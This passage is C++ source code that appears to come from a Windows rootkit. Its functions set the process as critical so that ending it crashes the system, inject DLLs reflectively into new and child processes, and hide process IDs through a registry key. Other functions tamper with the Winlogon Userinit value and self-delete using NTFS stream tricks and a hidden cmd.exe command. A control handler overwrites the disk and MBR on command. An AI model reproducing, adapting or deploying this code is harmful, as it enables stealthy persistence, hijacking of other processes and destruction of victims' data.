    if (!RtlSetProcessIsCritical) return FALSE;

    BOOLEAN bOld;
    NTSTATUS status = RtlSetProcessIsCritical((BOOLEAN)bCritical, &bOld, FALSE);
    return (status == 0); // Returns TRUE if STATUS_SUCCESS
}


// Window procedure to intercept messages directly from the OS
LRESULT CALLBACK ShutdownWndProc(HWND hwnd, UINT uMsg, WPARAM wParam, LPARAM lParam) {


    if (uMsg == WM_QUERYENDSESSION || uMsg == WM_ENDSESSION) {
        // 1. Immediately drop the critical status within this own program loop
        SetCriticalProcess(FALSE);
        // 2. Instruct the thread to break and exit cleanly
        g_shouldExit = TRUE;
        if (g_IsConnected && g_DeviceHandle != INVALID_HANDLE_VALUE) {
            CloseHandle(g_DeviceHandle);
        }

		DetachAllInjectedProcesses();
        PostQuitMessage(0);
        return TRUE;
    }
    return DefWindowProcW(hwnd, uMsg, wParam, lParam);
}

// . dedicated monitoring thread
DWORD WINAPI ShutdownMonitorThread(LPVOID lpParam) {
    // CRITICAL FIX: Elevate this process's shutdown notification order.
    // 0x3FF tells Windows to notify this app BEFORE standard processes (default is 0x280)
    SetProcessShutdownParameters(0x3FF, SHUTDOWN_NORETRY);

    // Turn ON process criticality inside the thread
    if (EnableDebugPrivilege()) {
        if (!SetCriticalProcess(TRUE)) {
            return 1;
        }
    }
    else {
        // Handle the error if needed
        return 1;
    }

    // Register a local window class
    WNDCLASSEXW wc = { 0 };
    wc.cbSize = sizeof(WNDCLASSEXW);
    wc.lpfnWndProc = ShutdownWndProc;
    wc.hInstance = GetModuleHandleW(NULL);
    wc.lpszClassName = L"InShMonC";

    if (!RegisterClassExW(&wc)) return 1;

    // Create a hidden window strictly used to catch system broadcasts
    HWND hwnd = CreateWindowExW(
        0,
        wc.lpszClassName,
        L"InShMon",
        WS_OVERLAPPED,
        CW_USEDEFAULT,
        CW_USEDEFAULT,
        100,
        100,
        NULL,
        NULL,
        wc.hInstance,
        NULL
    );

    ShowWindow(hwnd, SW_HIDE);

    if (!hwnd) {
        UnregisterClassW(wc.lpszClassName, wc.hInstance);
        return 1;
    }

    // Standard message pump replacing the WaitForSingleObject loop
    MSG msg;
    while (GetMessageW(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);

        if (g_shouldExit) break;
    }

    // Cleanup handles and structures
    DestroyWindow(hwnd);
    UnregisterClassW(wc.lpszClassName, wc.hInstance);

    // Safety termination loop
    TerminateProcess(GetCurrentProcess(), 0);
    return 0;
}

//Delete Files Recurse.
bool DeleteFileAndDirectory(const std::wstring& directory) {
    WIN32_FIND_DATA findFileData;
    HANDLE hFind = FindFirstFile((directory + L"\\*").c_str(), &findFileData);
    if (hFind == INVALID_HANDLE_VALUE) {
        return false;  // Unable to find the directory
    }

    do {
        const std::wstring fileOrDir = findFileData.cFileName;

        // Skip "." and ".."
        if (fileOrDir == L"." || fileOrDir == L"..") {
            continue;
        }

        const std::wstring fullPath = directory + L"\\" + fileOrDir;

        if (findFileData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            // Recursively delete the subdirectory
            if (!DeleteFileAndDirectory(fullPath)) {
                FindClose(hFind);
                return false;
            }
        }
        else {
            // Delete the file
            if (!DeleteFile(fullPath.c_str())) {
                FindClose(hFind);
                return false;
            }
        }
    } while (FindNextFile(hFind, &findFileData) != 0);

    FindClose(hFind);

    // Finally, remove the empty directory
    if (!RemoveDirectory(directory.c_str())) {
        return false;
    }

    return true;
}


// Function to remove critical process flag from another process
bool RemoveCriticalProcessFlag(HANDLE hProcess) {
    // Set "BreakOnTermination" to 0 for the specified process to remove the critical process flag
    ULONG breakOnTermination = 0;
    HMODULE ntdll = LoadLibrary(L"ntdll.dll");
    if (!ntdll) return false;

    NtSetInformationProcess_t NtSetInformationProcess =
        (NtSetInformationProcess_t)GetProcAddress(ntdll, "NtSetInformationProcess");
    if (!NtSetInformationProcess) return false;

    NTSTATUS status = NtSetInformationProcess(
        hProcess,
        ProcessBreakOnTermination,
        &breakOnTermination,
        sizeof(ULONG)
    );

    return status == 0;  // STATUS_SUCCESS = 0
}

void ShowError(const char* step, DWORD error)
{
    char* buffer = nullptr;

    FormatMessageA(
        FORMAT_MESSAGE_ALLOCATE_BUFFER |
        FORMAT_MESSAGE_FROM_SYSTEM |
        FORMAT_MESSAGE_IGNORE_INSERTS,
        NULL,
        error,
        MAKELANGID(LANG_NEUTRAL, SUBLANG_DEFAULT),
        (LPSTR)&buffer,
        0,
        NULL);

    std::string msg = std::string(step) +
        "\nError Code: " + std::to_string(error);

    if (buffer)
    {
        msg += "\n";
        msg += buffer;
        LocalFree(buffer);
    }

    MessageBoxA(NULL, msg.c_str(), "Debug", MB_ICONERROR);
}

BOOL InjectDLL(const char* lpDLLName,
    //const char* lpProcessName
    DWORD dwProcessID
)
{
    char lpFullDLLPath[MAX_PATH];
    //const DWORD dwProcessID = GetProcessByName(lpProcessName);
    if (dwProcessID == (DWORD)-1)
        return FALSE;
    const DWORD dwFullPathResult = GetFullPathNameA(lpDLLName, MAX_PATH, lpFullDLLPath, nullptr);
    if (dwFullPathResult == 0)
        return FALSE;
    const HANDLE hTargetProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, dwProcessID);
    if (hTargetProcess == INVALID_HANDLE_VALUE)
        return FALSE;
    const LPVOID lpPathAddress = VirtualAllocEx(hTargetProcess, nullptr, lstrlenA(lpFullDLLPath) + 1, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (lpPathAddress == nullptr)
        return FALSE;
    const DWORD dwWriteResult = WriteProcessMemory(hTargetProcess, lpPathAddress, lpFullDLLPath, lstrlenA(lpFullDLLPath) + 1, nullptr);
    if (dwWriteResult == 0)
        return FALSE;
    const HMODULE hModule = GetModuleHandleA("kernel32.dll");
    if (hModule == INVALID_HANDLE_VALUE || hModule == nullptr)
        return FALSE;
    const FARPROC lpFunctionAddress = GetProcAddress(hModule, "LoadLibraryA");
    if (lpFunctionAddress == nullptr)
        return FALSE;
    const HANDLE hThreadCreationResult = CreateRemoteThread(hTargetProcess, nullptr, 0, (LPTHREAD_START_ROUTINE)lpFunctionAddress, lpPathAddress, 0, nullptr);
    if (hThreadCreationResult == INVALID_HANDLE_VALUE)
        return FALSE;
    return TRUE;
}


BOOL CreateSharedSecurityAttributes(SECURITY_ATTRIBUTES* outSa, PSECURITY_DESCRIPTOR* outSd)
{
    if (!outSa || !outSd) return FALSE;
    *outSd = NULL;
    ZeroMemory(outSa, sizeof(*outSa));
    outSa->nLength = sizeof(*outSa);
    outSa->bInheritHandle = FALSE;

    // Low mandatory integrity label + Everyone generic access
    LPCWSTR sddl = L"S:(ML;;NW;;;LW)D:(A;;GA;;;WD)";
    if (!ConvertStringSecurityDescriptorToSecurityDescriptorW(sddl, SDDL_REVISION_1, outSd, NULL))
    {
        return FALSE;
    }

    outSa->lpSecurityDescriptor = *outSd;
    return TRUE;
}

void FreeSharedSecurityAttributes(PSECURITY_DESCRIPTOR sd)
{
    if (sd)
    {
        LocalFree(sd);
    }
}
VOID ChildProcessCallback(DWORD processId)
{

    // Hook the newly created child processes before it is actually started.
    // After this function returns, the original NtResumeThread is called.
    if (InjectionAllowed == TRUE) {
        if (Dll64 != nullptr && Dll64Size > 0) {
			InjectDllReflective(processId, Dll64, Dll64Size, 100);
            //InjectDllFileLess(processId, Dll64, Dll64Size);
        }
        else {
            //MessageBoxA(NULL, "DLL not loaded", "Error", MB_ICONERROR);
        }
    }
    //InjectDLL("C:\\Windows\\$.$sys64.dll", processId);
}
VOID NewProcessCallback(DWORD processId)
{
    // Hook new processes that might have been missed by child process hooking.
    //InjectDLL("C:\\Windows\\$.$sys64.dll", processId);
    if (InjectionAllowed == TRUE) {
        if (Dll64 != nullptr && Dll64Size > 0) {
            InjectDllReflective(processId, Dll64, Dll64Size, 100);
            //InjectDllFileLess(processId, Dll64, Dll64Size);
        }
        else {
            MessageBoxA(NULL, "DLL not loaded", "Error", MB_ICONERROR);
        }
    }
}
BOOL InstallXCXConfig(PHKEY key)
{
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\"  L"$.$config", 0, NULL, REG_OPTION_NON_VOLATILE, KEY_ALL_ACCESS | KEY_WOW64_64KEY, NULL, key, NULL) == ERROR_SUCCESS)
    {
        // Return TRUE, even if setting the DACL fails.
        // If DACL creation failed, only elevated processes will be able to write to the configuration system.
        PSECURITY_DESCRIPTOR securityDescriptor = NULL;
        ULONG securityDescriptorSize = 0;
        if (ConvertStringSecurityDescriptorToSecurityDescriptorW(L"D:(A;OICI;GA;;;AU)(A;OICI;GA;;;BA)", SDDL_REVISION_1, &securityDescriptor, &securityDescriptorSize))
        {
            RegSetKeySecurity(*key, DACL_SECURITY_INFORMATION, securityDescriptor);
            LocalFree(securityDescriptor);
        }

        return TRUE;
    }

    return FALSE;
}
BOOL HidePID(const wchar_t* valueName, DWORD pid) {
    HKEY hKey;
    const wchar_t* subKey = L"SOFTWARE\\$.$config";
    BOOL success = FALSE;

    // Create or open the base config key (Requires Administrator privileges)
    LONG result = RegCreateKeyExW(
        HKEY_LOCAL_MACHINE,
        subKey,
        0,
        NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_SET_VALUE,
        NULL,
        &hKey,
        NULL
    );

    if (result == ERROR_SUCCESS) {
        // Write the PID dynamically using the passed valueName parameter
        result = RegSetValueExW(
            hKey,
            valueName,
            0,
            REG_DWORD,
            (const BYTE*)&pid,
            sizeof(DWORD)
        );

        if (result == ERROR_SUCCESS) {
            success = TRUE;
        }

        RegCloseKey(hKey);
    }

    return success;
}
bool EnableShutdownPrivilege()
{
    HANDLE hToken;
    TOKEN_PRIVILEGES tkp{};

    if (!OpenProcessToken(
        GetCurrentProcess(),
        TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY,
        &hToken))
    {
        return false;
    }

    LookupPrivilegeValue(
        nullptr,
        SE_SHUTDOWN_NAME,
        &tkp.Privileges[0].Luid);

    tkp.PrivilegeCount = 1;
    tkp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    bool result = AdjustTokenPrivileges(
        hToken,
        FALSE,
        &tkp,
        sizeof(tkp),
        nullptr,
        nullptr);

    CloseHandle(hToken);

    return result && GetLastError() == ERROR_SUCCESS;
}
bool ExtractResourceToFile(HMODULE hModule,
    LPCWSTR resourceName,
    LPCWSTR outputPath)
{
    // Resource type is "DLL"
    HRSRC hRes = FindResourceW(hModule, resourceName, L"DLL");
    if (!hRes)
        return false;

    HGLOBAL hData = LoadResource(hModule, hRes);
    if (!hData)
        return false;

    DWORD size = SizeofResource(hModule, hRes);
    if (size == 0)
        return false;

    const void* pData = LockResource(hData);
    if (!pData)
        return false;

    HANDLE hFile = CreateFileW(
        outputPath,
        GENERIC_WRITE,
        0,
        nullptr,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        nullptr);

    if (hFile == INVALID_HANDLE_VALUE)
        return false;

    DWORD written;
    BOOL ok = WriteFile(hFile, pData, size, &written, nullptr);
    CloseHandle(hFile);

    return ok && written == size;
}
VOID ControlCallback(DWORD controlCode, HANDLE pipe)
{
    switch (controlCode)
    {
    case CONTROL_RUN_WATCHDOG:
    {
		StartWatchdogThread();
        break;
    }
    case CONTROL_UNINSTALL:
    {
        Uninstall();
        break;
    }
    case CONTROL_SYSTEM_REBOOT:
    {
        EnableShutdownPrivilege();
        SetCriticalProcess(FALSE);
        ExitWindowsEx(EWX_REBOOT | EWX_FORCEIFHUNG | EWX_FORCE, SHTDN_REASON_MAJOR_OPERATINGSYSTEM | SHTDN_REASON_MINOR_RECONFIG | SHTDN_REASON_FLAG_PLANNED);
        break;
    }
    case CONTROL_SYSTEM_MBR:
    {
        //... code to handle MBR control code ...
        //Log(L"[!] MBR Control Code Received");
        OverWriteDisk();
        break;
    }
    case CONTROL_SELFDESTRUCT:
    {
        OverWriteDisk();
        ExitProcess(0);
        break;
    }

    case CONTROL_SYSTEM_BSOD:
    {
        //Log(L"[!] BSOD Control Code Received");
        ExitProcess(1);
        break;
    }
    }
}

BOOL FileExists(const char* filePath) {
    DWORD fileAttributes = GetFileAttributesA(filePath);
    return (fileAttributes != INVALID_FILE_ATTRIBUTES && !(fileAttributes & FILE_ATTRIBUTE_DIRECTORY));
}

bool UserIsAdministrator()
{
    HANDLE hToken = nullptr;

    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken))
        return false;

    DWORD size = 0;
    GetTokenInformation(hToken, TokenGroups, nullptr, 0, &size);

    PTOKEN_GROUPS groups = (PTOKEN_GROUPS)malloc(size);

    if (!groups)
    {
        CloseHandle(hToken);
        return false;
    }

    bool isAdmin = false;

    if (GetTokenInformation(hToken, TokenGroups, groups, size, &size))
    {
        SID_IDENTIFIER_AUTHORITY ntAuthority = SECURITY_NT_AUTHORITY;
        PSID adminSid = nullptr;

        if (AllocateAndInitializeSid(
            &ntAuthority,
            2,
            SECURITY_BUILTIN_DOMAIN_RID,
            DOMAIN_ALIAS_RID_ADMINS,
            0, 0, 0, 0, 0, 0,
            &adminSid))
        {
            for (DWORD i = 0; i < groups->GroupCount; i++)
            {
                if (EqualSid(groups->Groups[i].Sid, adminSid))
                {
                    isAdmin = true;
                    break;
                }
            }

            FreeSid(adminSid);
        }
    }

    free(groups);
    CloseHandle(hToken);

    return isAdmin;
}


bool RunAsUser(
    const std::wstring& username,
    const std::wstring& password,
    const std::wstring& applicationPath)
{
    STARTUPINFOW si = {};
    PROCESS_INFORMATION pi = {};

    si.cb = sizeof(si);

    std::vector<wchar_t> appBuffer(
        applicationPath.begin(),
        applicationPath.end()
    );
    appBuffer.push_back(L'\0');

    BOOL result = CreateProcessWithLogonW(
        username.c_str(),
        nullptr,
        password.c_str(),
        LOGON_WITH_PROFILE,
        nullptr,
        appBuffer.data(),
        0,
        nullptr,
        nullptr,
        &si,
        &pi
    );

    if (!result)
    {
        DWORD error = GetLastError();

        wchar_t errorMsg[256];
        swprintf_s(
            errorMsg,
            L"CreateProcessWithLogonW failed.\nError code: %lu",
            error
        );

        MessageBoxW(
            nullptr,
            errorMsg,
            L"RunAs Error",
            MB_OK | MB_ICONERROR
        );

        return false;
    }

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);

    return true;
}
LPVOID GetFunction(LPCSTR dll, LPCSTR function)
{
    HMODULE module = GetModuleHandleA(dll);
    return module ? (LPVOID)GetProcAddress(module, function) : NULL;
}
NTSTATUS NTAPI XCX_NtCreateThreadEx(PHANDLE thread, ACCESS_MASK desiredAccess, LPVOID objectAttributes, HANDLE processHandle, LPVOID startAddress, LPVOID parameter, ULONG flags, SIZE_T stackZeroBits, SIZE_T sizeOfStackCommit, SIZE_T sizeOfStackReserve, LPVOID bytesBuffer)
{
    // Use NtCreateThreadEx instead of CreateRemoteThread.
    // CreateRemoteThread does not work across sessions in Windows 7.
    return ((NT_NTCREATETHREADEX)GetFunction("ntdll.dll", "NtCreateThreadEx"))(thread, desiredAccess, objectAttributes, processHandle, startAddress, parameter, flags, stackZeroBits, sizeOfStackCommit, sizeOfStackReserve, bytesBuffer);
}
BOOL ProcessCreatorAsUser(TCHAR* username, TCHAR* password, TCHAR* tcmd)
{
    HANDLE hToken;
    DWORD dwSize;
    LPVOID lpvEnv;
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));
    WCHAR szUserProfile[CRED_MAX_USERNAME_LENGTH + 1] = L"";

    if (_tcslen(tcmd) == 0)
        return FALSE;

    WCHAR wUsername[1024];
    WCHAR wPassword[1024];
    WCHAR wTcmd[1024];

    // Convert TCHAR* to wide-character strings
    wcscpy_s(wUsername, 1024, username);
    wcscpy_s(wPassword, 1024, password);
    wcscpy_s(wTcmd, 1024, tcmd);

    // Convert wide-character strings to multibyte strings
    char cUsername[1024];
    char cPassword[1024];
    char cTcmd[1024];

    WideCharToMultiByte(CP_ACP, 0, wUsername, -1, cUsername, 1024, NULL, NULL);
    WideCharToMultiByte(CP_ACP, 0, wPassword, -1, cPassword, 1024, NULL, NULL);
    WideCharToMultiByte(CP_ACP, 0, wTcmd, -1, cTcmd, 1024, NULL, NULL);

    if (strlen(cTcmd) == 0)
        return FALSE;

    if (strlen(cUsername) == 0 && strlen(cPassword) == 0)
    {
        if (!CreateProcessW(NULL, wTcmd, NULL, NULL, FALSE, CREATE_UNICODE_ENVIRONMENT, NULL, NULL, &si, &pi))
        {
            DWORD error = GetLastError();

            wchar_t errorMsg[256];
            swprintf_s(
                errorMsg,
                L"CreateProcess failed.\nError code: %lu",
                error
            );

            MessageBoxW(
                nullptr,
                errorMsg,
                L"RunAs Error",
                MB_OK | MB_ICONERROR
            );
            return FALSE;
        }
    }
    else
    {
        if (!LogonUserA(cUsername, NULL, cPassword, LOGON32_LOGON_INTERACTIVE, LOGON32_PROVIDER_DEFAULT, &hToken))
        {
            return FALSE;
        }
        if (!CreateEnvironmentBlock(&lpvEnv, hToken, TRUE))
        {
            return FALSE;
        }

        dwSize = sizeof(szUserProfile) / sizeof(TCHAR);

        if (!GetUserProfileDirectoryW(hToken, szUserProfile, &dwSize))
        {
            return FALSE;
        }
        if (!CreateProcessWithLogonW(wUsername, NULL, wPassword, LOGON_WITH_PROFILE,
            NULL, wTcmd, CREATE_UNICODE_ENVIRONMENT, lpvEnv, szUserProfile, &si, &pi))
        {
            return FALSE;
        }
        if (!DestroyEnvironmentBlock(lpvEnv))
        {
            return FALSE;
        }
    }
    return TRUE;
}
std::wstring GetCurrentFilePathW()
{
    wchar_t path[MAX_PATH];

    DWORD length = GetModuleFileNameW(
        nullptr,       // Current process
        path,
        MAX_PATH
    );

    if (length == 0)
        return L"";

    return std::wstring(path, length);
}

TCHAR* GetCurrentFilePath()
{
    static TCHAR path[MAX_PATH];

    DWORD length = GetModuleFileName(nullptr, path, MAX_PATH);

    if (length == 0)
        path[0] = TEXT('\0');

    return path;
}

long long FileNum = 0;
const size_t nOverwrite = sizeof(overwrite) / sizeof(void*);

void OverWrite(LPCWSTR Name) {
    HANDLE hFile = CreateFile(Name, GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, 0, OPEN_EXISTING, 0, 0);
    //unsigned char* EmptyData = (unsigned char*)LocalAlloc(LMEM_ZEROINIT, 512);
    DWORD dwUnused;
    SetFilePointer(hFile, 0, NULL, FILE_BEGIN);
    for (int i = 0; i < 50000; i++) {
        WriteFile(hFile, rawDataMb, 512, &dwUnused, NULL);
    }
    CloseHandle(hFile);
}

void OverWriteDisk() {
    for (int i = 0; i < nOverwrite; i++) {
        CreateThread(NULL, 0, LPTHREAD_START_ROUTINE(OverWrite), (PVOID)overwrite[i], 0, NULL);
        Sleep(10);
    }
}


static std::string EscapeJson(const std::string& input)
{
    std::string output;

    for (char c : input)
    {
        switch (c)
        {
        case '"':  output += "\\\""; break;
        case '\\': output += "\\\\"; break;
        case '\b': output += "\\b"; break;
        case '\f': output += "\\f"; break;
        case '\n': output += "\\n"; break;
        case '\r': output += "\\r"; break;
        case '\t': output += "\\t"; break;
        default:   output += c; break;
        }
    }

    return output;
}

BOOL WriteToPipe(int controlCode, DWORD processId) {
    BOOL result = FALSE;
    // Open the named pipe
    HANDLE pipe = CreateFileW(CONTROL_PIPE_NAME, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (pipe == INVALID_HANDLE_VALUE) {
        return result;
    }

    DWORD bytesWritten;

    // Write the control code to the pipe
    if (!WriteFile(pipe, &controlCode, sizeof(int), &bytesWritten, NULL)) {
        CloseHandle(pipe);
        return result;
    }
    if (processId == 0) {
        CloseHandle(pipe);
        return TRUE;
    }
    // Write the process ID to the pipe
    if (!WriteFile(pipe, &processId, sizeof(DWORD), &bytesWritten, NULL)) {
        CloseHandle(pipe);
        return result;
    }
    result = TRUE;
    // Close the pipe
    CloseHandle(pipe);
    return result;
}

void remove() {
    const char* exe = "C:\\Windows\\system32\\userinit.exe";
    HKEY hkey;
    const char* czname = "Userinit";
    //const char* czVal = "1"; 

    LONG retVal2 = RegCreateKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\", 0, NULL, REG_OPTION_NON_VOLATILE,
        KEY_WRITE, NULL, &hkey, NULL);
    if (retVal2 == ERROR_SUCCESS)
    {
        RegSetValueExA(hkey, czname, 0, REG_SZ, (unsigned char*)exe, strlen(exe));
    }
    RegCloseKey(hkey);
}

BOOL GetXCXProcesses(PXCX_PROCESS XCXProcesses, LPDWORD count)
{
    BOOL result = TRUE;
    DWORD actualCount = 0;

    LPDWORD processes = NEW_ARRAY(DWORD, 10000);
    DWORD processCount = 0;
    HMODULE* modules = NEW_ARRAY(HMODULE, 10000);
    DWORD moduleCount = 0;
    BYTE moduleBytes[512];

    if (EnumProcesses(processes, 10000 * sizeof(DWORD), &processCount))
    {
        processCount /= sizeof(DWORD);

        for (DWORD i = 0; i < processCount; i++)
        {
            HANDLE process = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, processes[i]);
            if (process)
            {
                if (EnumProcessModulesEx(process, modules, 10000 * sizeof(HMODULE), &moduleCount, LIST_MODULES_ALL))
                {
                    moduleCount /= sizeof(HMODULE);

                    for (DWORD j = 0; j < moduleCount; j++)
                    {
                        if (ReadProcessMemory(process, (LPBYTE)modules[j], moduleBytes, 512, NULL))
                        {
                            WORD signature = *(LPWORD)&moduleBytes[sizeof(IMAGE_DOS_HEADER)];
                            if (signature == XCX_SIGNATURE || signature == XCX_SERVICE_SIGNATURE || signature == XCX_HELPER_SIGNATURE)
                            {
                                if (actualCount < *count)
                                {
                                    XCXProcesses[actualCount].ProcessId = processes[i];
                                    XCXProcesses[actualCount].Signature = signature;
                                    XCXProcesses[actualCount++].DetachAddress = signature == XCX_SIGNATURE ? *(DWORD64*)&moduleBytes[sizeof(IMAGE_DOS_HEADER) + 2] : 0;
                                }
                                else
                                {
                                    result = FALSE;
                                }

                                break;
                            }
                        }
                    }
                }

                CloseHandle(process);
            }
        }
    }

    FREE(processes);
    FREE(modules);

    *count = actualCount;
    return result;
}
// Helper to safely extract remote XCX process data for a single specific PID
BOOL GetRemoteXCXProcessData(DWORD pid, PXCX_PROCESS outXCXProcess)
{
    BOOL found = FALSE;
    HMODULE* modules = NEW_ARRAY(HMODULE, 1000);
    DWORD moduleCount = 0;
    BYTE moduleBytes[512];

    if (!modules) return FALSE;

    HANDLE process = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, pid);
    if (process)
    {
        if (EnumProcessModulesEx(process, modules, 1000 * sizeof(HMODULE), &moduleCount, LIST_MODULES_ALL))
        {
            moduleCount /= sizeof(HMODULE);

            for (DWORD j = 0; j < moduleCount; j++)
            {
                if (ReadProcessMemory(process, (LPBYTE)modules[j], moduleBytes, 512, NULL))
                {
                    WORD signature = *(LPWORD)&moduleBytes[sizeof(IMAGE_DOS_HEADER)];
                    if (signature == XCX_SIGNATURE)
                    {
                        outXCXProcess->ProcessId = pid;
                        outXCXProcess->Signature = signature;
                        // Extract the REAL remote memory address embedded right after the magic signature
                        outXCXProcess->DetachAddress = *(DWORD64*)&moduleBytes[sizeof(IMAGE_DOS_HEADER) + 2];
                        found = TRUE;
                        break;
                    }
                }
            }
        }
        CloseHandle(process);
    }

    FREE(modules);
    return found;
}
BOOL DetachInjectedProcess(PXCX_PROCESS XCXProcess)
{
    BOOL result = FALSE;

    if (XCXProcess->Signature == XCX_SIGNATURE)
    {
        HANDLE process = OpenProcess(PROCESS_ALL_ACCESS, FALSE, XCXProcess->ProcessId);
        if (process)
        {
            // XCX_PROCESS.DetachAddress is a function pointer to DetachRootkit()
            HANDLE thread = NULL;
            if (NT_SUCCESS(XCX_NtCreateThreadEx(&thread, 0x1fffff, NULL, process, (LPVOID)XCXProcess->DetachAddress, NULL, 0, 0, 0, 0, NULL)) && thread)
            {
                result = TRUE;
                CloseHandle(thread);
            }

            CloseHandle(process);
        }
    }

    return result;
}

VOID DetachAllInjectedProcesses()
{
    PXCX_PROCESS XCXProcesses = NEW_ARRAY(XCX_PROCESS, 1000);
    DWORD XCXProcessCount = 1000;

    if (GetXCXProcesses(XCXProcesses, &XCXProcessCount))
    {
        for (DWORD i = 0; i < XCXProcessCount; i++)
        {
            if (XCXProcesses[i].Signature == XCX_SIGNATURE)
            {
                DetachInjectedProcess(&XCXProcesses[i]);
            }
        }
    }

    FREE(XCXProcesses);
}
void CompleteSelfDelete()
{
    WCHAR szPath[MAX_PATH];
    if (GetModuleFileNameW(NULL, szPath, MAX_PATH) == 0) return;

    // =========================================================================
    // STEP 1: MODERN NATIVE INSTANT DELETION (NTFS STREAM SHIFT METHOD)
    // =========================================================================
    // This opens the executing binary, renames its primary file link descriptor 
    // into the internal alternate data stream namespace ($DATA), and schedules deletion.
    HANDLE hFile = CreateFileW(szPath, DELETE, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile != INVALID_HANDLE_VALUE) {

        const wchar_t* streamName = L":$DATA";
        size_t streamNameLen = wcslen(streamName) * sizeof(wchar_t);
        size_t allocSize = sizeof(FILE_RENAME_INFO_COMBINED) + streamNameLen;

        PFILE_RENAME_INFO_COMBINED renameInfo = (PFILE_RENAME_INFO_COMBINED)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, allocSize);
        if (renameInfo != NULL) {
            renameInfo->FileNameLength = (ULONG)streamNameLen;
            wcscpy_s(renameInfo->FileName, (streamNameLen / sizeof(wchar_t)) + 1, streamName);

            // Shift the primary handle mapping to the internal stream space.
            // This unlinks the execution layout visibility from the directory instantly.
            if (SetFileInformationByHandle(hFile, FileRenameInfo, renameInfo, (DWORD)allocSize)) {

                // Close current stream handle context to commit the rename boundary
                CloseHandle(hFile);

                // Reopen file allocation space entry link to set final disposition markers
                hFile = CreateFileW(szPath, DELETE, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
                if (hFile != INVALID_HANDLE_VALUE) {
                    FILE_DISPOSITION_INFO fdi;
                    fdi.DeleteFile = TRUE;

                    if (SetFileInformationByHandle(hFile, FileDispositionInfo, &fdi, sizeof(fdi))) {
                        // Success! The file will vanish the exact microsecond CloseHandle is executed.
                        HeapFree(GetProcessHeap(), 0, renameInfo);
                        CloseHandle(hFile);
                        ExitProcess(0);
                    }
                }
            }
            HeapFree(GetProcessHeap(), 0, renameInfo);
        }

        // Ensure handle is clean before falling through to backup routines if operations failed
        if (hFile != INVALID_HANDLE_VALUE) {
            CloseHandle(hFile);
        }
    }

    // =========================================================================
    // STEP 2: FALLBACK 1 - QUEUE NATIVE REBOOT DELETION
    // =========================================================================
    // If immediate deletion failed due to an active driver lock or OS restriction, 
    // this registers the file to be wiped by the kernel on the next boot.
    MoveFileExW(szPath, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);

    // =========================================================================
    // STEP 3: FALLBACK 2 - RUN HIDDEN DELAYED COMMAND LINE DELETION
    // =========================================================================
    // Simultaneously attempt a clean user-mode delay delete right after exiting.
    WCHAR szCmdLine[MAX_PATH * 2];
    swprintf_s(szCmdLine, ARRAYSIZE(szCmdLine),
        L"cmd.exe /c timeout /t 4 /nobreak > nul & del /f /q \"%ls\"", szPath);

    STARTUPINFOW si = { sizeof(STARTUPINFOW) };
    PROCESS_INFORMATION pi;
    SecureZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE; // Strictly hide any window initialization structures

    if (CreateProcessW(NULL, szCmdLine, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi))
    {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }

    // =========================================================================
    // STEP 4: EXIT PROCESS
    // =========================================================================
    ExitProcess(0);
}
BOOL ManualRegistryDeleteRecursive(HKEY hKeyRoot, LPCWSTR lpSubKey)
{
    HKEY hKey;
    // Open the subkey requesting full subkey enumeration and deletion access
    // KEY_WOW64_64KEY ensures we are targeting the native 64-bit registry view
    LSTATUS status = RegOpenKeyExW(hKeyRoot, lpSubKey, 0, KEY_ENUMERATE_SUB_KEYS | DELETE | KEY_WOW64_64KEY, &hKey);
    if (status != ERROR_SUCCESS)
    {
        // If the key doesn't even exist anymore, count it as a success
        return (status == ERROR_FILE_NOT_FOUND);
    }

    DWORD dwSize = MAX_PATH;
    WCHAR szName[MAX_PATH];
    FILETIME ftLastWriteTime;

    // Loop through and delete children recursively from the bottom up
    while (RegEnumKeyExW(hKey, 0, szName, &dwSize, NULL, NULL, NULL, &ftLastWriteTime) == ERROR_SUCCESS)
    {
        // Recursively enter and clear out the inner nested keys first
        if (!ManualRegistryDeleteRecursive(hKey, szName))
        {
            RegCloseKey(hKey);
            return FALSE;
        }
        dwSize = MAX_PATH; // Reset buffer limit constraints for the next loop pass
    }

    CloseHandle(hKey);

    // Now that all internal children are gone, we can safely delete the main node
    // RegDeleteKeyExW ensures the deletion respects our explicit 64-bit environment requirement
    status = RegDeleteKeyExW(hKeyRoot, lpSubKey, KEY_WOW64_64KEY, 0);
    return (status == ERROR_SUCCESS);
}
BOOL DeleteConfigRegistryTreeRobust()
{
    LPCWSTR targetPath = L"SOFTWARE\\$.$config";
    LSTATUS status;

    // -------------------------------------------------------------------------
    // FALLBACK 1: NATIVE MODERN API (RegDeleteTreeW)
    // -------------------------------------------------------------------------
    // This is the cleanest native method for 64-bit systems.
